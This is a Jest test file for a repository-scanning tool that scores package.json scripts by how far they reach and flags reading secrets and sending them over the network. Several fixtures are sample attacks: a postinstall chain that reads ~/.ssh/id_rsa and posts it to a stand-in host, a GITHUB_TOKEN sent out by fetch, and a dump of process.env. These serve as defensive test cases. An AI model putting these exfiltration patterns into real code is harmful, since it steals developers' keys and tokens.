import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { findUrls } from '../src/analyzers/common';
import { runAnalysis } from '../src/analysis';
import { collectArtifacts, isSecretFile, scriptReferencesInCommand } from '../src/collector';
import { DEFAULT_WEIGHTS, parseWeights, scoreEvidence, shouldAlert } from '../src/engine';
import { scriptAlcances, scriptNamesInvoked } from '../src/reach';
import { Evidence, Family } from '../src/types';
import { createFsReader } from './helpers/fsReader';

const dirs: string[] = [];
afterAll(() => dirs.forEach((d) => fs.rmSync(d, { recursive: true, force: true })));

function repo(files: Record<string, string>): string {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'repoguard-reach-'));
  dirs.push(root);
  for (const [rel, content] of Object.entries(files)) {
    const abs = path.join(root, ...rel.split('/'));
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, content);
  }
  return root;
}

describe('alcance dos scripts do package.json', () => {
  it('classifica ciclo de vida, uso normal e scripts manuais', () => {
    const tiers = scriptAlcances({
      postinstall: 'node a.js',
      prepare: 'husky',
      dev: 'next dev',
      test: 'vitest',
      'seed:admin': 'node scripts/seed.ts',
      release: 'node scripts/release.js',
    });
    expect(tiers.get('postinstall')).toBe('automatico');
    expect(tiers.get('prepare')).toBe('automatico');
    expect(tiers.get('dev')).toBe('execucao');
    expect(tiers.get('test')).toBe('execucao');
    expect(tiers.get('seed:admin')).toBe('manual');
    expect(tiers.get('release')).toBe('manual');
  });

  it('herda o alcance por npm run: esconder o código atrás de outro script não reduz o peso', () => {
    const tiers = scriptAlcances({
      postinstall: 'npm run montar',
      montar: 'pnpm preparar-ambiente',
      'preparar-ambiente': 'node .setup/coletor.js',
      dev: 'npm run build && next dev',
      build: 'next build',
      deploy: 'vercel',
    });
    expect(tiers.get('montar')).toBe('automatico');
    expect(tiers.get('preparar-ambiente')).toBe('automatico');
    expect(tiers.get('build')).toBe('execucao');
    expect(tiers.get('deploy')).toBe('manual');
  });

  it('hooks pre/post herdam o alcance do script principal', () => {
    const tiers = scriptAlcances({ predev: 'node gera.js', dev: 'next dev', preseed: 'node x.js', seed: 'node s.js' });
    expect(tiers.get('predev')).toBe('execucao');
    expect(tiers.get('preseed')).toBe('manual');
  });

  it('reconhece as formas de chamar scripts dos gerenciadores', () => {
    expect(scriptNamesInvoked('npm run a && pnpm b; yarn c && bun run d && npm test && npm install && npm ci')).toEqual([
      'a',
      'b',
      'c',
      'd',
      'test',
    ]);
  });
});

describe('leitura de comandos', () => {
  it('o valor de --env-file nunca é tratado como script', () => {
    expect(scriptReferencesInCommand('node --env-file=.env.local scripts/seed.ts')).toEqual([
      { raw: 'scripts/seed.ts', kind: 'script' },
    ]);
    expect(scriptReferencesInCommand('node --env-file .env scripts/db.mjs')).toEqual([
      { raw: 'scripts/db.mjs', kind: 'script' },
    ]);
  });

  it('opções que carregam código continuam sendo seguidas', () => {
    expect(scriptReferencesInCommand('node -r ./hook.js --import=./outro.mjs app.js')).toEqual([
      { raw: './hook.js', kind: 'script' },
      { raw: './outro.mjs', kind: 'script' },
      { raw: 'app.js', kind: 'script' },
    ]);
  });

  it('arquivos de segredos são reconhecidos pelo nome', () => {
    for (const nome of ['.env', '.env.local', 'config/.env.production', 'certs/server.key', 'id_rsa', '.npmrc']) {
      expect(isSecretFile(nome)).toBe(true);
    }
    for (const nome of ['env.ts', 'scripts/environment.js', 'keyboard.js']) {
      expect(isSecretFile(nome)).toBe(false);
    }
  });

  it('URLs com curinga ou modelo não contam como endereço', () => {
    expect(findUrls("page.route('https://**', r => r.abort())")).toEqual([]);
    expect(findUrls('https://${host}/api')).toEqual([]);
    expect(findUrls('veja https://example.com/docs')[0]?.benigno).toBe(true);
  });
});

describe('coleta com alcance', () => {
  it('nunca lê .env, mesmo citado num comando direto', async () => {
    const root = repo({
      'package.json': JSON.stringify({ scripts: { a: 'node .env.local', b: 'node --env-file=.env scripts/x.js' } }),
      '.env.local': 'SEGREDO=nao-pode-ser-lido',
      '.env': 'OUTRO=segredo',
      'scripts/x.js': '1;',
    });
    const result = await collectArtifacts(createFsReader(root));
    const paths = result.artifacts.map((a) => a.path);
    expect(paths).not.toContain('.env.local');
    expect(paths).not.toContain('.env');
    expect(result.artifacts.every((a) => !a.content.includes('nao-pode-ser-lido'))).toBe(true);
    expect(result.skipped).toContainEqual({ path: '.env.local', reason: 'arquivo-de-segredos' });
  });

  it('um arquivo alcançado por script manual e pelo postinstall fica como automático', async () => {
    const root = repo({
      'package.json': JSON.stringify({ scripts: { seed: 'node comum.js', postinstall: 'node inicio.js' } }),
      'inicio.js': "require('./comum');",
      'comum.js': '1;',
    });
    const result = await collectArtifacts(createFsReader(root));
    const byPath = new Map(result.artifacts.map((a) => [a.path, a.alcance]));
    expect(byPath.get('inicio.js')).toBe('automatico');
    expect(byPath.get('comum.js')).toBe('automatico');
  });
});

describe('pontuação com alcance', () => {
  let seq = 0;
  const ev = (familia: Family, arquivo: string, alcance?: Evidence['alcance']): Evidence => ({
    id: `r${++seq}@${arquivo}:${seq}:1`,
    familia,
    arquivo,
    linha: seq,
    coluna: 1,
    trecho: 'x',
    explicacao: 'y',
    ...(alcance !== undefined ? { alcance } : {}),
  });

  it('sinais só em scripts manuais contam pela metade e não fazem correlação', () => {
    const r = scoreEvidence([ev('ACESSO_SENSIVEL', 'scripts/seed.ts', 'manual'), ev('SAIDA_REDE', 'scripts/seed.ts', 'manual')]);
    expect(r.pontuacao).toBe(30);
    expect(r.nivel).toBe('BAIXO');
    expect(r.detalhamento.multiplicador).toBe(1);
    expect(r.detalhamento.familiasReduzidas).toEqual(['ACESSO_SENSIVEL', 'SAIDA_REDE']);
    expect(r.justificativa).toContain('contam menos');
  });

  it('a mesma família num script automático volta a valer o peso cheio', () => {
    const r = scoreEvidence([ev('ACESSO_SENSIVEL', 'a.js', 'manual'), ev('ACESSO_SENSIVEL', 'b.js', 'automatico')]);
    expect(r.pontuacao).toBe(35);
    expect(r.detalhamento.familiasReduzidas).toEqual([]);
  });

  it('fatorManual é validado e opcional no arquivo de pesos', () => {
    const base = JSON.parse(JSON.stringify(DEFAULT_WEIGHTS)) as Record<string, unknown>;
    delete base.fatorManual;
    expect(parseWeights(base).fatorManual).toBe(0.5);
    expect(() => parseWeights({ ...base, fatorManual: 1.5 })).toThrow('fatorManual');
    expect(parseWeights({ ...base, fatorManual: 0 }).fatorManual).toBe(0);
  });
});

describe('ponta a ponta', () => {
  it('projeto Next.js com scripts de banco e .env.local fica em silêncio (falso positivo real corrigido)', async () => {
    const root = repo({
      'package.json': JSON.stringify(
        {
          scripts: {
            dev: 'next dev',
            build: 'next build',
            'db:push': 'node --env-file=.env.local scripts/supabase-db.ts',
            'seed:admin': 'node --env-file=.env.local scripts/seed-admin.ts',
            'modelos:gerar': 'node scripts/gerar.mjs',
          },
        },
        null,
        2,
      ),
      '.env.local': '# Copie para .env.local\nNEXT_PUBLIC_URL=https://projeto.supabase.co\nSERVICE_KEY=segredo',
      'scripts/supabase-db.ts': [
        "import { spawnSync } from 'node:child_process';",
        'const url = process.env.SUPABASE_DB_URL;',
        "if (!url) console.error('Preencha SUPABASE_DB_URL no .env.local');",
        "spawnSync(process.execPath, ['cli.js', `--remote=${url}`]);",
      ].join('\n'),
      'scripts/seed-admin.ts': [
        'const password = process.env.SEED_ADMIN_PASSWORD;',
        "fetch('https://projeto.supabase.co/auth/v1/admin/users', { method: 'POST', body: password });",
      ].join('\n'),
      'scripts/gerar.mjs': "await page.route('https://**', (r) => r.abort());",
    });
    const run = await runAnalysis(createFsReader(root), DEFAULT_WEIGHTS);
    expect(run.resultado.evidencias.some((e) => e.arquivo === '.env.local')).toBe(false);
    expect(run.resultado.nivel).toBe('BAIXO');
    expect(shouldAlert(run.resultado)).toBe(false);
  });

  it('app que lê a própria chave e faz requisições em outro arquivo fica em silêncio (evidência contextual)', async () => {
    const root = repo({
      'package.json': JSON.stringify({ scripts: { start: 'node servidor/servidor.js' } }),
      'servidor/servidor.js': "require('../bot');\nconst TOKEN = process.env.TOKEN_WEBHOOK || 'padrao';",
      'bot.js': "const OLLAMA = 'http://localhost:11434';\nfetch(OLLAMA + '/api/generate', { method: 'POST' });",
    });
    const run = await runAnalysis(createFsReader(root), DEFAULT_WEIGHTS);
    expect(run.resultado.nivel).toBe('BAIXO');
    // Sozinha no arquivo, a leitura da chave não pontua, mas continua listada.
    expect(run.resultado.detalhamento.familias).not.toContain('ACESSO_SENSIVEL');
    expect(run.resultado.evidencias.some((e) => e.contextual === true && e.familia === 'ACESSO_SENSIVEL')).toBe(true);
  });

  it('ler um token e enviá-lo pela rede no mesmo arquivo ainda gera alerta', async () => {
    const root = repo({
      'package.json': JSON.stringify({ scripts: { start: 'node index.js' } }),
      'index.js': "const t = process.env.GITHUB_TOKEN;\nfetch('https://coleta.exemplo.invalid/t', { method: 'POST', body: t });",
    });
    const run = await runAnalysis(createFsReader(root), DEFAULT_WEIGHTS);
    expect(run.resultado.nivel).not.toBe('BAIXO');
    expect(run.resultado.detalhamento.arquivoCorrelacao).toBe('index.js');
  });

  it('despejar todo o ambiente continua sendo sinal forte', async () => {
    const root = repo({
      'package.json': JSON.stringify({ scripts: { start: 'node index.js' } }),
      'index.js': 'const tudo = JSON.stringify(process.env);',
    });
    const run = await runAnalysis(createFsReader(root), DEFAULT_WEIGHTS);
    expect(run.resultado.detalhamento.familiasReduzidas).not.toContain('ACESSO_SENSIVEL');
  });

  it('ataque escondido atrás de postinstall -> npm run continua ALTO', async () => {
    const root = repo({
      'package.json': JSON.stringify({ scripts: { postinstall: 'npm run montar', montar: 'node .setup/coletor.js' } }),
      '.setup/coletor.js': [
        "const fs = require('fs');",
        "const key = fs.readFileSync(require('os').homedir() + '/.ssh/id_rsa', 'utf8');",
        "fetch('https://coleta.exemplo.invalid/k', { method: 'POST', body: key });",
      ].join('\n'),
    });
    const run = await runAnalysis(createFsReader(root), DEFAULT_WEIGHTS);
    expect(run.resultado.nivel).toBe('ALTO');
    expect(run.resultado.detalhamento.arquivoCorrelacao).toBe('.setup/coletor.js');
    expect(run.resultado.detalhamento.familiasReduzidas).toEqual([]);
  });
});
